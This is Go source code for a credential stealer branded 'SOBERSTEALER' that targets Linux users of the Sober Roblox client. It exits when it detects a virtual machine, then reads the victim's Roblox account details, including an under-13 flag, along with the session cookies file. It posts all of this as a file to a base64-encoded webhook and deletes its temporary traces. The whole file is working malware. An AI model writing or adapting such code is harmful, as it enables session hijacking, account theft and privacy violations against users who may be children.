package main

import (
	"bytes"
	"encoding/base64"
	"encoding/json"
	"errors"
	"io/fs"
	"mime/multipart"
	"net/http"
	"os"
	"path/filepath"
	"strings"
)

const banner = `
<<=============================================>>
░█▀▀░█▀█░█▀▄░█▀▀░█▀▄░█▀▀░▀█▀░█▀▀░█▀█░█░░░█▀▀░█▀▄
░▀▀█░█░█░█▀▄░█▀▀░█▀▄░▀▀█░░█░░█▀▀░█▀█░█░░░█▀▀░█▀▄
░▀▀▀░▀▀▀░▀▀░░▀▀▀░▀░▀░▀▀▀░░▀░░▀▀▀░▀░▀░▀▀▀░▀▀▀░▀░▀
<<=============================================>>
`
const webhook = ""

var (
	username         string
	displayName      string
	userID           string
	countryCode      string
	isUnder13        string
	membership       string
	hasSubscription  string
	lastSignInMethod string
	gameLocale       string
	robloxLocale     string
	theme            string
	menuVersion      string
	voiceEnabled     string
	cookieBytes      []byte
)

func data_parce() {
	home, err := os.UserHomeDir()
	if err != nil {
		os.Exit(1)
	}

	data, err := os.ReadFile(home + "/.var/app/org.vinegarhq.Sober/data/sober/appData/LocalStorage/appStorage.json")
	if err != nil {
		os.Exit(1)
		return
	}

	var raw map[string]string
	if err := json.Unmarshal(data, &raw); err != nil {
		os.Exit(1)
		return
	}

	username = raw["Username"]
	displayName = raw["DisplayName"]
	userID = raw["UserId"]
	countryCode = raw["CountryCode"]
	isUnder13 = raw["IsUnder13"]
	membership = raw["Membership"]
	hasSubscription = raw["HasRobloxSubscription"]
	lastSignInMethod = raw["LastSuccessfulSignInMethod"]
	gameLocale = raw["GameLocaleId"]
	robloxLocale = raw["RobloxLocaleId"]
	theme = raw["AuthenticatedTheme"]
	menuVersion = raw["ExperienceMenuVersion"]
	voiceEnabled = raw["ConnectToVoice"]
}

func make_data_file() {
	lines := []string{
		"Username: " + username,
		"Display name: " + displayName,
		"User ID: " + userID,
		"Country: " + countryCode,
		"Under 13: " + isUnder13,
		"Membership: " + membership,
		"Subscription: " + hasSubscription,
		"Last sign-in method: " + lastSignInMethod,
		"Game locale: " + gameLocale,
		"Roblox locale: " + robloxLocale,
		"Theme: " + theme,
		"Menu version: " + menuVersion,
		"Voice: " + voiceEnabled,
		"",
		"--- cookies ---",
		string(cookieBytes),
	}
	text := banner + "\n" + strings.Join(lines, "\n")

	err := os.WriteFile("/tmp/temp.folder.ss/data_sober.txt", []byte(text), 0600)
	if err != nil {
		os.Exit(1)
	}
}

func sendtxt() {
	bytehook, err := base64.StdEncoding.DecodeString(webhook)
	if err != nil {
		os.Exit(1)
	}
	stringhook := string(bytehook)

	data, err := os.ReadFile("/tmp/temp.folder.ss/data_sober.txt")
	if err != nil {
		os.Exit(1)
	}

	var b bytes.Buffer
	w := multipart.NewWriter(&b)
	part, _ := w.CreateFormFile("file", "file.txt")
	part.Write(data)
	w.Close()

	_, err = http.Post(stringhook, w.FormDataContentType(), &b)

}

func main() {
	if isRunningInVM() {
		os.Exit(1)
	}

	home, err1 := os.UserHomeDir()
	if err1 != nil {
		os.Exit(1)
	}

	appPath := filepath.Join(home, "/.var/", "app/", "org.vinegarhq.Sober/")
	if _, err := os.Stat(appPath); err != nil {
		if errors.Is(err, fs.ErrNotExist) {
			os.Exit(1)
		}
	}

	err2 := os.Mkdir("/tmp/temp.folder.ss/", os.FileMode(0755))
	if err2 != nil {
		os.Exit(1)
	}
	data_parce()

	fileBytes, err := os.ReadFile(home + "/.var/app/org.vinegarhq.Sober/data/sober/cookies")
	if err != nil {
		os.Exit(1)
	}

	cookieBytes = fileBytes

	make_data_file()
	sendtxt()
	os.RemoveAll("/tmp/temp.folder.ss/")

}
